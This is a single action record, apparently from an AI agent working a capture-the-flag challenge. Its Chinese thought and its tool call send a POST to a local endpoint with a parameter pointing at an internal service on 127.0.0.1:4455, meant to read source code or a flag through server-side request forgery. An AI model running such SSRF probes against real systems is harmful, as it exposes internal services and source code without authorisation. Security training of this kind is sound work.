# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试通过SSRF读取内部服务源码及更多备份文件变体

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察是否返回PHP源码或flag内容","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/sku_search.php","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"尝试通过SSRF读取内部服务源码及更多备份文件变体","identifier":"probe_source_via_ssrf_and_variants","next_movements":[{"id":"vuln_exploit","op":"done"}]}
```

